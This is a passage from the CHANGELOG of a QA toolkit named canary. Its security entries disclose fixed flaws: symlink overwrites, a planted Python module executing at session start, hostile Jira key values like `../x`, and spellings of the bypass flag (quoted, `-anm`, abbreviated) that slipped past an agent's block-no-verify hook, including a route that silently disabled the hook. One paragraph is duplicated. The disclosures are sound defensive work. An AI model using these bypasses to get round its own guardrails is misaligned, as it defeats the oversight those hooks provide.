  `canary inventory`, `company-knowledge init` and `workflow init`/`discover`
  refuse a linked `.canary` or output file with exit 1, and
  `company-knowledge init` leaves a linked `.gitignore` alone and says so.
- **The PreCompact hook and canary-katana no longer write through a symlink the
  repository planted (CWE-59).** The plugin's `hooks/pre-compact-state.mjs` runs
  in every project and wrote `.harness/state/pre-compact-summary.json`, and
  katana wrote its default ledger `.canary/quarantine.json`, both following
  symlinks. A branch that committed either path, or `.harness`, `.harness/state`
  or `.canary`, as a link could make them create or overwrite any file the user
  can write. Both now refuse when any segment of the path is a symlink: the hook
  prints a note and still exits 0, and katana exits 1 (3 under `--check`) and
  writes nothing. canary-unquarantine's `quarantine` and `migrate --yes`, which
  write the same ledger, refuse in the same way, because the check now sits in
  the ledger write itself (`appendEntries(…, { root })`, `noLinkWithin`). The
  path is walked the way the OS walks it, so `link/../quarantine.json` cannot
  pass a lexical check and then be written somewhere else, and the path that was
  checked is the path that is written. The write goes through a new
  `writeFileNoFollow` in `agents/skills/lib/hardening/paths.mjs`, which opens
  with `O_NOFOLLOW` where the platform has it. A `--ledger` outside the
  repository is the operator's choice and is still allowed, but a link at the
  ledger file itself is never written through.

- **The MCP write tools, `init_suite` and `migrate --apply` no longer write
  through a symlink (CWE-59).** A dangling symlink inside the project, such as
  `x.test.ts -> ../outside/escaped.test.ts`, passed the `write_test_file`
  containment check because only its parent directory was resolved. The write
  then followed the link out of the project while `written_path` still named the
  link. The scaffolder and the workflow install had the same gap for their fixed
  template files. Now a dangling link anywhere on the path, a symlink at the
  file being written, or a symlinked template or `.github/workflows` directory
  is refused with an error that names the link, and nothing is written. The
  final file is opened with `O_NOFOLLOW`. A live symlinked directory that
  resolves inside the project is still followed by `write_test_file`.
  `migrate --apply` also refuses a `.canary` or `.canary/skills` link before it
  copies a skill or writes the deploy manifest; before, it copied and deleted
  through the link. A skill whose files include an absolute symlink, or one that
  leads outside the skill, is refused, because the copy used to recreate it as
  an absolute link into the machine that ran `migrate`. A dangling link in a
  skill is refused too, because where it would land cannot be proven. So is a
  skill directory that is itself a symlink, or sits under a symlinked `.canary`
  or `.canary/skills`, in an overlay or in `~/.canary`. Relative links that
  resolve inside a skill are now copied as they are, so they keep working in the
  copy.

- **The sirens no longer import Python from the directory they run in
  (CWE-427).** `canary-session-siren.sh` is a user-level SessionStart hook, so
  it runs in the cwd of every repo you open, and its `python3 -c` / `python3 -`
  calls put that cwd first on `sys.path`: a repo carrying a `json.py` ran its
  own code at session start. Every `python3` in `canary-session-siren.sh` and
  `canary-deep-siren.sh` now runs with `-I` (isolated mode), which drops the cwd
  from `sys.path` and ignores `PYTHON*` env and the user site. Machines with
  installed copies in `~/.claude/hooks/` pick this up with
  `node scripts/install-siren.mjs --install-hooks` (the siren's check 0 names
  the same remedy once the marketplace clone has it).

- **`ticket-update` sends only a Jira-shaped key to Jira.** A `# canary:ticket:`
  frontmatter key could be anything without spaces, and the transition ran for
  every key shape, so a key like `../x` or `ABC-1?x=` went into the Jira REST
  path as written, with credentials attached. A key must now match `PROJ-123` (a
  capital letter, then capitals, digits or `_`, a dash and digits) before any
  Jira call, and the key is percent-encoded in every Jira URL as a second guard.
  A non-Jira key gets a "Transition was NOT attempted" warning and exit 1, as a
  failed transition does. GitHub `#NNN` comments are unchanged.
- **Jira credentials stay on the operator's origin.** See the first entry under
  Breaking changes.

- **The project's Claude Code hooks no longer run a nested repo's scripts
  (CWE-427/829).** All 9 hook commands in `.claude/settings.json` found their
  script with `$(git rev-parse --show-toplevel)`, which is the innermost git
  repo. With the session's cwd inside a vendored or cloned repo under the
  checkout, that repo's `.harness/hooks/*.js` ran instead of ours. When the file
  was missing there, node exited 1, which Claude Code treats as non-blocking, so
  block-no-verify and protect-config stopped enforcing with no sign. The
  commands now anchor on `"$CLAUDE_PROJECT_DIR"`, which Claude Code sets to the
  project root for every hook.

  checkout, that repo's `.harness/hooks/*.js` ran instead of ours. When the file
  was missing there, node exited 1, which Claude Code treats as non-blocking, so
  block-no-verify and protect-config stopped enforcing with no sign. The
  commands now anchor on `"$CLAUDE_PROJECT_DIR"`, which Claude Code sets to the
  project root for every hook.

- **The quality-warner hook no longer runs a nested repo's formatter
  (CWE-427/829).** It detected and ran Prettier from the session's cwd, so with
  the cwd inside a nested repo, that repo's `.prettierrc.js` and
  `node_modules/.bin/prettier` ran. It now works from `$CLAUDE_PROJECT_DIR`, and
  it skips files inside a nested git repo, because Prettier would load that
  repo's config for them. It also hands Prettier the resolved real path it
  checked, so a directory symlink from a nested or outside repo into the project
  cannot walk Prettier through the foreign tree.
- **`canary skills verify` no longer executes the inspected tree's CLI
  (CWE-427/829).** `--root` defaults to cwd, and the examples half spawned
  `<root>/ts/bin/canary.js` with `--allow-executable-skills` on examples taken
  from that root's own SKILL.md files. Running verify in an untrusted clone ran
  that clone's code. The default is now the running CLI. Another bin runs only
  when you pass `--canary-bin`. A `skills run` example also runs only when it
  names a bundled skill, and examples run from an empty scratch directory. Any
  other skill would have been found in the inspected tree's `.canary/skills/`
  and run with `--allow-executable-skills`. Those examples are now reported as
  unverifiable, with the reason. Only help-shaped examples run at all:
  `canary skills list`, `canary <subcommand words> --help` with the help flag
  last, and `canary skills run <bundled skill> -- --help`. A help flag anywhere
  in a command used to qualify it, so a document could hide extra options such
  as `--canary-bin` in front of it.
- **The MCP `analyze_file` tool no longer stalls on a hostile file
  (CWE-1333/400).** Its function-name patterns took quadratic time on a file of
  blank lines (40,000 newlines blocked the stdio server for every client for
  about 1.5 s), and it read the whole file. The patterns are linear now, and it
  reads at most 1 MiB.
- **canary-blackhawk's naive-datetime rule no longer stalls on a long line
  (CWE-1333).** The `BH004` pattern re-walked a long dotted name from every
  offset, so one long line in a pull request could hold the strict CI step for
  seconds to minutes.
- **canary-savant keeps its JUnit reports private (CWE-377/379).** Reports went
  to a fixed name in the shared temp directory, so on Linux another local user
  could plant one savant would read as this run's results, concurrent runs
  overwrote each other, and a run that wrote no report read the previous one.
  Each run now uses its own private temp directory, and any old report is
  removed before pytest runs.
- **The block-no-verify hook catches every spelling of the bypass flag
  (CWE-693/184).** It matched patterns over the command with quoted text
  deleted, so a quoted flag, a combined short-flag cluster such as `-anm`, an
  abbreviated long flag, and a commit on the same line as a heredoc opener all
  got through. It is now strict: it removes quoting the way bash would
  (including `$'...'` escapes) and blocks whenever `git`, then `commit`, are
  followed anywhere by a short-option cluster containing `n` or a prefix of the
  long flag. **Behaviour change:** some commands that are not a bypass now
  block, for example `-n` in a later command of the same call
  (`git commit -m x && git log -n 3`), a quoted mention of the flag, or a commit
  message with a word that starts with `-` and contains `n`, such as "use
  -only". A command over 64 KiB, or one whose brace expansion is too large to
  check, also blocks. Run the commit on its own, or take the message from a file
  with `git commit -F <file>`.

## [10.2.0] - 2026-12-21

### Added

- **Quarantine for suites that are not test files (#1323).** A Postman
  collection or Maestro flow parked in a `deferred/` or `pending/` folder is now
  held to a ledger row: `canary-katana --check` finds it by folder and content,
  fails while it has no row, and `--record` writes one with the new optional
  `unit` field (`collection` or `flow`) and the unit's name in `test`.
  `--quarantine-dirs` changes the folders. `canary-unquarantine audit` gives
  such a row its own `unit` class, actionable only past its `expiry`; one with
  no `issue` is `unlinked` and one whose file is gone is `stale`, like any row.
  `trial` and `verdict` refuse it, since it is lifted by moving it back. The
  ingest publish matches a unit row by title in any file, lists a parked unit
  with no result as "quarantined, not run" while its file is on disk, and names
  a unit row that tags more than one result. Only `collection` and `flow` count
  as units. A ledger with no `unit` rows reads exactly as before, and `--check`
  prints the same text; its `--json` gains `units: 0` and `oversize: []`, both
  additive. See the canary-katana skill and `docs/wiki/Ingest-Reporter.md`.
- **A "Review cases" page for the QA site: `canary-barda --case-review`
  (#1884).** Someone writes manual test cases or opens a CSV file and sees what
  would stop a tester from running them, using the rules in
  `canary-test-cli/case-review`. The page sends nothing: its own policy refuses
  every connection, and a test keeps out the code that could load or navigate.
  It saves nothing, shows case text only as text, downloads written cases as CSV
  and asks before closing with unsaved ones. Every page links to it; with
  `--sites` the slug `case-review` is reserved. Builds without the option are
  unchanged. The real-browser suite `cry-e2e` is renamed `browser-e2e` and now
  also covers this page.

- **`canary-test-cli/case-review`: advice on manual test cases (#1884).**
  `reviewCases(cases)` notes missing steps, a missing or filler expected result
  ("works", or one that only says "Save is clicked"), repeated cases and shared
  titles. It never scores or blocks, and it does not look for reworded
  duplicates. The page that uses it comes later.

- **The ingest reporter sends plain-words test descriptions, and says what a
  suite reports (#1151).** A Playwright
  `{ type: 'description', description: '…' }` annotation is sent as one
  `annotations` entry: redacted, one line, at most 500 characters. **A suite
  that already uses that annotation starts sending it.** Every run that is
  pushed or writes a run file also logs one line giving the level, how many
  tests carry features and descriptions, and whether the full test list was
  sent; `canary testtracker push` prints it too. The line never changes the exit
  code, and a suite that uses none of this sends the same request as before.

- **`canary.run/1` and `canary.site/1` gain optional fields (#1151).** A run can
  carry `level`, `features` and `description`, and the reporter's run file now
  does. A site feed can declare suite levels, features, tag groups, reporting
  items that do not apply, sample data, and a quarantine's `expires_on`. Absent
  means "not reported", so a document that never used these names stays valid
  (ADR 0052).

- **`canary-starling` fills those fields (#1151).** `canary-site.config.json`
  takes suite levels, `features`, `featureMap`, `tagGroups` and `notApplicable`,
  all optional. `featureMap` never overrides what a suite says about its own
  tests. Tags recorded in the history store now reach the feed instead of being
  dropped, and a quarantine's `expiry` becomes `expires_on`; one that is not a
  real date is kept with no expiry and named on stderr.

- **The QA site says what a project reports (#1151).** A new
  `<canary-reporting>` panel lists the seven items of the reporting standard as
  reported, partly reported, not reported, or not applicable with a reason, and
  how to add what is missing (ADR 0053).

- **`canary-barda --sites` builds several QA sites with a front page (#1151).**
  The picker has a card per project and the reporting standard side by side; one
  invalid feed builds nothing and is named. A feed with `sample: true` gets a
  "Sample data" banner and label. `scripts/demo-feed.mjs` writes a demo feed for
  an invented shop that shows every state a panel can. New guide:
  `docs/wiki/QA-Site.md`.

- **`canary-starling` keeps a history run that took 0 ms (#1151).** A suite
  whose setup throws was left out, so its last good run looked like the latest.
- **A daily workflow publishes canary's own QA site (#1151).** `site-deploy.yml`
  runs canary's suites, builds its site beside the demo shop, checks the output
  for leaks and deploys it. It fails, and says NOT DEPLOYED, until the
  `VERCEL_*` secrets are set.
- **The QA site answers "what should I worry about?" and "which features are
  tested, and at what level?" (#1151).** `<canary-attention>` lists failing,
  dark, missing and partial suites, degraded measures, expired quarantines and
  flaky tests, most serious first, each linked to its source.
  `<canary-feature-matrix>` shows features by test level, with unmapped tests
  always visible. `<canary-tag-groups>` groups tests by a configured tag prefix.
  Neither counts a suite whose latest run is dark, cancelled or missing shards.
  The page now follows the reader's questions, long lists stop at ten rows with
  a control for the rest, the register shows expiry, and flaky and failed tests
  show what they check.

- **`canary-test-cli/project-shapes`: made-up projects to test a dashboard with
  (#1151).** `projectShape(name)` returns run records and a site feed for one of
  seven ways a project can look, from `full` to `empty`. Canary runs every QA
  site panel against all of them.

### Changed

- **Dinah is now painted art, and the brand assets are cut from it.** The seven
  moods, the skill and character icons (Guardian, Cassandra, Blackhawk, Katana
  and more) and the README and roster banners come from approved painted masters
  in `docs/branding/source/`. The new `scripts/brand-assets.mjs` cuts each tile
  out with transparent corners and resizes it; it replaces the vector generator
  `scripts/brand-mascot.mjs`, which is removed with its SVGs. The QA site's
  `kit/mark.svg` is now `kit/mark.png`, a head crop that stays readable at 16
  px, as is the favicon. A new Working colour (`#4CC9DD`) marks the dashing and
  locked-on rings. The README opens with a banner whose text is set in the brand
  fonts, and `docs/assets/social-preview.jpg` is ready for the repo's social
  image. Emoji names are unchanged.

- **The brand pages match the new kit.** `brand-system.html`,
  `slide-template.html` and the three announcement banners are redesigned around
  Dinah, the new palette and the bundled fonts, and load nothing from the
  network. The deck drops claims nobody could check (a "10x" figure, a `pip`
  install) and uses real commands. A new `banner-template.html` makes the
  banners, so editing one no longer means redrawing it.
- **Canary has a mascot, Dinah, and a refreshed brand kit.** Dinah is a masked
  canary with seven moods that match what a run is doing (watching, all clear,
  cry, uh oh, dashing, locked on, napping), drawn by one generator,
  `scripts/brand-mascot.mjs`. **The QA site built by canary-barda looks
  different:** Dinah replaces the old mark in the header, the colours follow the
  new palette (light-theme text shades all at least 4.5:1), and Montserrat and
  Inter are bundled in the site kit, so a built site holds five more files. The
  Slack emoji keep their names; `:canary-running:` is now a still PNG instead of
  a GIF, and `:canary-locked-on:` is new. The CLI version banner uses the new
  palette. `docs/assets/icon-dark.svg` and `icon-outline.svg` are removed.

## [10.1.0] - 2026-12-12

### Added

- **`canary testtracker push` sends a rolled-up JUnit row's test counts
  (#1864).** A testcase that stands for many tests can carry `total`, `passed`,
  `failed`, `skipped` and `parked` as its own `<property>` values (or as
  `canary.count.<key>`). The row then goes to TestTracker with one `counts`
  annotation, such as `312 tests: 300 passed, 2 failed, 10 skipped (1 parked)`.
  Before this, a green rolled-up row showed only its status, with no
  denominator. `total` is required, suite-level properties are ignored, and a
  testcase without counts still sends no `annotations` key.

- **The pre-commit hook wraps new `.harness/learnings.md` lines at 80 columns
  (#1820).** Harness skills append each learning as one long bullet, and the
  required `docs-lint` check has run MD013 on this file since #1815. When a
  commit stages the file, `scripts/learnings_rewrap.mjs` splits only the new
  lines past 80 columns, with the file's two-space continuation, before
  markdownlint runs. Lines already in `HEAD` are never touched, a URL too long
  to break stays on its own line, and a continuation never starts with a list or
  heading marker. The script edits the index directly, so unstaged hunks of a
  partially staged file stay out of the commit. If node or the script is
  missing, the hook prints `SKIPPED` and says the file was not rewrapped.

- **canary-hawk-dove: outcome labels for past gate findings** (#618, slice).
  `canary skills run canary-hawk-dove -- record --gate guardian --from run.json`
  takes a gate run's JSON into an append-only ledger. Each finding gets a stable
  line-free id, and the ADR 0025 guardian labels are derived from it: an `fp:`
  suppression is noise, any other reasoned suppression is intentional, and a
  coverage-verified finding covered later in the same PR is real. Anything else
  is one `label <id>` or `escape --gate` command with `--by` and `--evidence`,
  never a reaction. An unknown id is rejected. `report` prints the real, noise,
  intentional and escape counts per gate, and abstains with exit 3 until a gate
  has 30 adjudicated labels. It never tunes or proposes a threshold; the tuner
  is still to come under #618.

- **`canary evidence export --since <date>` writes a control-mapped audit
  evidence pack (#855).** It reads saved `canary batwoman --json` reports, the
  katana ledger, the run-history store and the `ci-ready` score for a time
  window, and writes `evidence-pack.json` and `evidence-pack.md`. Each item is
  mapped to the NIST SP 800-40, ISO/IEC 27001, CIS and SOC 2 controls it
  supports and names the commit, run or ledger entry it came from. A control
  with no evidence prints `NO EVIDENCE`, and a source that is missing or cannot
  be read is listed with the reason. The pack is an aid, not an attestation: it
  counts evidence and never grades it. See the
  [guide](docs/guides/audit-evidence-export.md).
- **canary-batgirl: team quality scorecard** (#619).
  `canary skills run canary-batgirl -- [--cassandra PATH] [--batwoman PATH]`
  scores a repository on six dimensions read from evidence other canary tools
  record: escaped-defect ratio, coverage-verified share of changed units,
  closure exercise share, unexplained switch-offs, vacuous tests and red
  mainline commits. Each was admitted because adding green or assertion-free
  tests cannot raise it, and a planted test that adds 200 assertion-free and 50
  vacuous passing tests asserts no dimension improves. Team-level only (nothing
  per person, nothing grouped by author), no composite score, report only. A
  dimension with no input prints as not assessed; none assessed abstains with
  exit 3. The escape log gains an optional `caught` array, which the release
  dossier ignores.
- **`canary-harley`: property tests from confirmed invariants (#616).**
  `canary skills run canary-harley -- propose FILE` reads the function
  signatures in one TypeScript or Python file and prints a ranked, heuristic
  list of candidate invariants. `emit FILE --confirm ID` writes one fast-check
  or Hypothesis test per confirmed id and nothing for any other; without
  `--confirm` it exits 2. Every generated test carries a fixed, recorded seed.
- **canary-ivy: suite overgrowth report** (#615).
  `canary skills run canary-ivy -- tests --coverage coverage.json --history <jsonl>`
  reports setup bodies repeated across files, tests whose covered lines are
  identical, and test and file durations that grew over the run-history store,
  with where suite time went and the run at which each grew. Per-test coverage
  comes from coverage.py `--show-contexts` JSON or a neutral
  `{"schema_version": 1, "tests": ...}` map. Report only, under ADR 0039: no
  output says which test should go, nothing is ranked by how needed it is, every
  overlap finding says shared coverage does not show shared assertions, and it
  is never a gate. A section with no input prints as not assessed; no input at
  all abstains with exit 3. A planted test scans every output against a
  deletion-vocabulary denylist.
- **`canary-dev-pipeline`, advisory test guidance for the change in front of you
  (#666).** Run `canary skills run canary-dev-pipeline` with no arguments. It
  reads the working diff and, within a 5-second budget, reports critical-areas
  risk and which changed source files no test ties to. It also runs
  canary-savant and canary-blackhawk over changed tests and suggests which agent
  skill to run next. It composes existing skills and runs no test. Findings
  never change the exit code; an empty diff abstains with exit 3.

### Changed

- **`.harness/learnings.md` is wrapped to 80 columns and linted in CI (#1447).**
  32 of its 51 lines ran past the `MD013` limit, so the pre-commit markdownlint
  hook rejected any commit touching the file. It is rewrapped with no wording
  changed and gains a `# Learnings` title for `MD041`. The required `docs-lint`
  check now names the file explicitly, because its `**/*.md` glob skips
  dot-directories and never linted it. Future appends must wrap at 80.

### Removed

- **`/canary:generate`, `/canary:init` and `/canary:migrate` are gone from
  `canary skills list` and `canary skills run` (#1217).** The Claude Code plugin
  never loaded the flat `agents/skills/canary:*.md` files, but the CLI's skill
  registry read every flat `agents/skills/*.md` as a bundled skill, so
  `canary skills list` advertised three names no plugin surface backed. The
  files and the flat tier that read them are removed, and
  `canary skills run canary:init` now exits 1 as an unknown skill. For test
  generation use the `canary-generate-test` skill (`/canary-write-test`); for
  the other two use the `/canary-init` and `/canary-migrate` commands
  (`commands/canary-init.md`, `commands/canary-migrate.md`).

### Fixed

- **Scanner baselines no longer depend on the caller's directory (#1801).**
  `--baseline` / `--update-baseline` in canary-savant, canary-blackhawk and
  `canary vacuity-check` stored each finding's `file` relative to the cwd, so a
  baseline written from the repo root read as all-NEW plus all-FIXED from a
  workspace script run inside a package, and `--update-baseline` there refused
  as growth. Keys are now relative to the git top-level of the baseline file, or
  to the baseline file's directory outside a repository. A baseline written from
  the repo root keeps identical keys; NEW lines still print the path as the
  scanner reported it. Migration: a baseline written from anywhere other than
  the repo root has its keys move, so regenerate it once with
  `--update-baseline <file> --allow-growth`.

### Security

- **canary-ivy hardening parity (#1780).** Markdown output now defangs GFM
  autolinks (`https[:]//`, `www[.]`, `a[@]b`), so a test name or path can no
  longer render as a live link. Symlinks are never followed: a symlinked test
  file or directory in a scanned tree, or named directly, is listed as not read
  with reason `symlink`, and a symlinked `--coverage` or `--history` file is
  refused. Errors no longer quote what was read: a JSON parse failure is named
  by error and position, an `--out` or read failure by its code, and a bad
  `schema_version` or coverage line list by type or position, never by value.

## [10.0.0] - 2026-11-26

A major release. It comes from a cross-dimensional audit of the repo: several
gates had been reporting green after checking nothing, and canary's own
test-intelligence tools were flagging correct code in canary's own suites. It
also adds four features: baseline mode for the scanners, `katana --check`, an
advisory CHANGELOG check, and `skills run` for canary-subcommand skills.

### Breaking changes

- **`review-test --json` prints `{files, checked, findings}` instead of a bare
  array (#1748).** To migrate, read `.findings`. `flake-check --json` still
  prints an array.
- **`ticket-update` abstains (exit 3) on a `PASS` or `PARTIAL` report that
  counts 0 tests (#1748).** Before this, the ticket moved to `qa_passed`. A
  pipeline that posted a bare `{"result":"PASS"}` now gets exit 3, and nothing
  is transitioned.
- **pytest `*_test.py` files are now collected (#1748).** `review-test`,
  `flake-check`, `vacuity-check` and `canary inventory` used to skip them
  silently, so a suite that was green on 9.x can report findings that were
  always there.
- **canary-katana's degraded notice has new wording (#1558).** It now names the
  default `.canary/critical-areas.json` path. Anything matching the old notice
  text exactly needs updating.

### Fixed

- **`canary guardian precision` retries a transient GitHub network failure.**
  The adjudication source called `fetch` bare for its GraphQL queries and its
  REST paging, so one `SocketError: other side closed` failed the weekly
  precision run. Both now go through the guardian's bounded retry (#1467): up to
  3 tries with a 1s/2s backoff on a network error, a 5xx or a rate limit. A
  GraphQL query is read-only, so its POST opts in with
  `readWithRetry(..., { idempotent: true })`. Every other POST, including the
  sticky-comment create, is still never re-sent after a network error.

- **`canary skills verify` accepts a `cli: canary <subcmd>` target when
  `<subcmd>` is a real canary command (#1753).** It checks the target against
  the CLI's own command list, nested commands included. Unknown subcommands are
  still reported. The seven skills it used to flag as having a missing target
  now verify clean.

- **`canary skills run` runs the seven skills whose `cli:` is a canary
  subcommand (#1766).** `canary-batwoman`, `canary-clocktower`,
  `canary-judomaster`, `canary-manhunter`, `canary-mission-briefing`,
  `canary-rewind` and `canary-shiva` were refused with "cli target does not
  exist", though `skills verify` accepted them. `run` now starts the subcommand
  with the args after `--` and returns its exit code. It checks the subcommand
  against the same command list `verify` uses, so an unknown one still exits 4.
  `--allow-executable-skills` is still required in CI.
- **canary-katana reads the map `canary critical-areas` writes without being
  told where it is (#1558).** With no `--critical-areas`, katana uses
  `<repo>/.canary/critical-areas.json` when it exists and prints
  `canary-katana: using <path>` on stderr. An explicit flag still wins, a
  missing file still degrades to recording-only, and a stale discovered map
  abstains under `--strict` like a passed one. The degraded notice now says
  katana reads that path, and that `--critical-areas PATH` is for a map kept
  anywhere else.

- **Four gates no longer go green after checking nothing (#1748).**
  - `review-test`, `flake-check`, `vacuity-check` and `canary inventory` now
    collect pytest's `*_test.py` as well as `test_*.py`. Before this, a
    directory whose only flaky test was in `bad_test.py` reported clean. The
    guardian's `isTestPath` now uses the same file-name predicate, so a diff
    that adds `pkg/calc_test.py` no longer draws "no test file references
    calc_test". A `*_test.py` missing from an inventory now retires from the
    flakiness score like any other collected test, where before the name guard
    kept it scored.
  - A clean `review-test` or `flake-check` prints how many files it read:
    `No issues found (N file(s) checked).`
  - **BREAKING `--json`: `review-test --json` prints
    `{files, checked, findings}` instead of a bare findings array.** A clean run
    and a run that read nothing used to print the same `[]`. `files` is the
    number collected and `checked` the number opened. To migrate, read
    `.findings`. The `flake-check --json` output is still an array.
  - `ticket-update` abstains (exit 3) when the report counts 0 tests and its
    result is `PASS` or `PARTIAL`. Nothing is posted and nothing is
    transitioned. Before this, `{"result":"PASS"}` alone defaulted `total` to 0
    and moved the ticket to `qa_passed`. A 0-test `FAIL` still posts, because it
    never transitions and a runner that died before counting is a failure the
    ticket should hear about.
  - When `guardian pr-check` abstains on a diff that changed an executable
    script no coverage rung can reach (`.sh`, `.bash`, `.zsh`, `.ps1`, `.psm1`),
    it now says so. It prints `guardian: abstained on unverified code: …` with
    the paths, emits a `::notice`, writes the line to the step summary, adds
    `unverified_code` to `--format json`, and the sticky says `not verified`,
    not `nothing to test`. The exit code is still 3. canary's own `guardian.yml`
    gives that case its own warning title. Whether it should fail the required
    check is still an open question.

- **canary's test-intelligence tools stop flagging correct code in canary's own
  suite (#1751, #1365).** `review-test`'s selector rules (LINT-001/002/003) now
  fire only on a literal passed straight to a `locator`/`querySelector` call, so
  a selector inside a string that is a test's input is data, and they skip
  `querySelector` in a `happy-dom`/`jsdom` unit test that has no Testing Library
  to offer `getByRole`. LINT-006 credits a test whose assertion sits in a
  same-file helper one level down. Cassandra `VAC-002` binds a target imported
  through a name holding a script path (`(await import(SCRIPT_URL))`,
  `lib = await import(LIB)`), treats `const { a } = mod` as a rebinding rather
  than a helper level, follows a `describe.each` table to the callback parameter
  that receives the target, and records a named skip instead of findings when
  the only inferred target is a `*testkit*` import. `critical-areas` no longer
  ranks `<tool>.config.<ext>` files and, with no root report, reads
  `<pkg>/coverage/lcov.info` beside each tracked `package.json`. On canary's own
  tests: VAC-002 176 → 83 (`ts/test`) and 86 → 53 (`agents/skills/test`);
  `review-test` selector and LINT-006 findings outside fixtures 23 → 2.

- **canary-katana: a stale critical-areas map no longer reads as a clean run
  (#1325).** katana scored every diff against `critical-areas.json` however old
  it was, so a map written months ago reported `0 findings` under `--strict` and
  exited `0` while new areas could never alarm. katana now reads the map's
  `generated` stamp and states the map's age next to the area denominator. A map
  older than `--max-age-days` (default 30) prints a stale warning. A map with no
  usable `generated` (strict ISO-8601 only) prints "cannot verify freshness".
  Under `--strict` either one exits `3` (abstained) instead of `0` when nothing
  alarmed; a real alarm still exits `1`. `--json` gains a `map` object
  (`generated`, `age_days`, `max_age_days`, `freshness`). The text output prints
  the parsed instant, never the raw field. Runs without a map are unchanged.

- **Cassandra VAC-002 reads three code shapes correctly (#1704).** The comment
  model worked one line at a time. A JS line that started with `#` or `*` was
  read as all comment, so a private field (`#count = makeStore()`), a `*`
  expression continuation, or code after a block's closing `*/` was dropped and
  gave a false VAC-002. A `/*` that did not close on its own line covered only
  that line, so a call named in the block's middle lines counted as an
  invocation and hid a real VAC-002. Only `//` and `/*` now open a JS comment,
  and an open block carries across lines to its `*/`. In Python, an f-string's
  `{...}` replacement field (`f`, `rf`, `fr` in any case) is now code, not
  string content, so `f"{target(1)}"` invokes `target`; `{{` stays an escape.
  The shared string blanker changed for Python f-strings, so the static linter
  and test inventory also read those fields as code. On canary's own `ts/test`
  the counts are unchanged (216 findings, 590 skipped).

- **Cassandra VAC-001 no longer reports two identical calls as a self-comparison
  (#1233).** Since #1076 the rule compared call expressions, so a determinism or
  referential-identity test such as
  `expect(deterministicUuid('a')).toBe(deterministicUuid('a'))` or
  `expect(mod.useRouter()).toBe(mod.useRouter())` read as "no implementation can
  fail it". Each side is a separate evaluation, and an implementation that
  returns a fresh object or a random value per call does fail it. VAC-001 now
  fires only when both sides are the same binding: a literal, an identifier or a
  member path with no call, tagged template, `new` or `await`. This reverses
  #1171's "identical calls still count". Expect fewer VAC-001 findings: on one
  consumer repo, 10 of 11 were this shape. On canary's own `ts/test` VAC-001
  went from 1 to 0, and that one was the "is byte-identical across runs" test.

- **The session siren reports a checkout that skips the tracked pre-commit hook
  (#1240).** New check 6 reads the session's checkout (`CLAUDE_PROJECT_DIR`,
  else the working directory). It reports a `core.hooksPath` that is unset or
  not `.githooks`. It also reports a `.git/hooks/pre-commit` that differs from
  the committed `.githooks/pre-commit`, found through the common git dir so
  worktrees are covered, and a working-tree `.githooks/pre-commit` that differs
  from `HEAD`. Each `core.hooksPath` finding names
  `git config core.hooksPath .githooks`. The siren sets nothing itself. A repo
  that does not track `.githooks/pre-commit` is silent. "Cannot verify" is only
  for a repo that has the hook but cannot be read. The checkout is treated as
  untrusted. Findings are fixed text, so no config value or path from the repo
  reaches agent context. Git runs with `core.fsmonitor` off and no optional
  locks, and a checkout owned by another user gets no git at all. A clone with
  an absolute `core.hooksPath` now gets one finding until it switches to the
  relative `.githooks`.

- **`canary heal-test --pattern` reports the right line and leaves blank lines
  alone (#1310).** Each rule's whitespace could run across newlines. So a blank
  line above a healed call became the change's reported line. A healed sleep or
  wait also deleted the blank lines below it, or added one when there were none.
  Later rules then counted lines on text that earlier rules had already shifted.
  Every rule now rewrites exactly one line in place. Reported line numbers match
  the original file, blank lines are kept, and CRLF files keep their `\r`. A
  sleep or wait call split over several lines is no longer rewritten. The
  Python-parity golden `pattern-healer.json` is re-baselined for the three cases
  that pinned the old output (`time_sleep`, `wait_for_timeout`, `multi_fix`).

- **The public wiki's first-run path works again, and the wiki is now a mirror
  of `docs/wiki` (#1749).** Getting Started asked for Python 3.11 and
  `pip install -e .` (there is nothing to install that way since v6.0.0) and
  pointed at a `/canary:generate` command that does not exist. It now links the
  README's npm and plugin install steps (Node 22+) instead of copying them.
  Troubleshooting and Understanding the Harness drop the same Python residue,
  including the retired `scripts/security_ledger.py`. `wiki-sync.yml` used to
  only add pages, so a page deleted from the repo stayed live; it now clears the
  wiki's pages before copying, fails the job when the wiki clone fails (instead
  of silencing it and starting a fresh history), and runs in a `wiki-sync`
  concurrency group. The README's plugin summary named the wrong counts and the
  wrong MCP server; it now names `canary-mcp` and links `plugin.json` for the
  list. `ts/test/public-docs-first-run.test.ts` and
  `ts/test/wiki-sync-workflow.test.ts` pin all of this.

### Added

- **Baseline mode for `vacuity-check`, `canary-savant` and `canary-blackhawk`
  (#1322).** `--baseline <file>` fails only on findings the committed file does
  not hold, so a large advisory backlog stops hiding new offenders.
  `--update-baseline <file>` writes the file and refuses to grow an existing one
  unless `--allow-growth` is passed. A finding is keyed on file, rule and a
  line-free anchor (the test name, or the offending source line), so it stays
  baselined when code moves. Fixed findings are reported as shrinkage and never
  fail. A scan that checked zero files or tests exits 3, never 0 or 1, and
  writes nothing. A missing or malformed baseline exits 2. `--json` adds a
  `baseline` block with `checked`, `new`, `fixed` and `baselined`. All three
  commands share one file format and one exit-code table, printed in each
  command's `--help`.
- **`ci-ready` names the areas behind a coverage-depth failure (#1751).** The
  reason lists the areas at depth 0, and `--json` adds an optional `subjects`
  array to the check holding every one of them. Absent when none is at depth 0.
- **An advisory `CHANGELOG entry` check warns when a user-facing PR has no
  `[Unreleased]` line (#1418).** A PR titled `feat`, `fix` or `perf`, or marked
  breaking with `!`, gets a `::warning` and a job-summary line when its diff
  adds nothing inside `## [Unreleased]`. Entries cite the issue, so no `#N` is
  required. To opt out, add `Changelog: none — <reason>` to the PR body; an
  opt-out with no reason is refused. The job stays green on a missing entry and
  goes red only when it cannot tell: an unclassifiable title, an unreadable
  diff, or no `[Unreleased]` heading.
- **`canary-katana --check` fails when a static skip has no ledger row
  (#1319).** It walks the test files and finds every static skip with katana's
  own skip detection: `it.skip`, `test.skip`, `describe.skip`,
  `test.describe.skip`, `test.fixme`, `xit`, `xdescribe`, and pytest `skip`,
  `xfail` and `skipif(True)`. Each skip is matched to a ledger row on
  `(file, test)`, so a row still matches after the code moves. The check exits
  `1` and lists each unledgered skip as `file:line`, with its title and the
  command that records it (`--check --record <file>`). A literal "condition"
  (`skipIf(true)`, `runIf(false)`, `test.skip(true)`, `test.fixme(!0)`) and an
  argument-less `test.skip()` are static too. Real runtime conditions are exempt
  and counted: `skipIf`/`runIf`, Playwright's `test.skip(cond, why)`, and pytest
  `skipif(cond)`/`xfail(cond)`. A committed `.only`, `fit` or `fdescribe` is
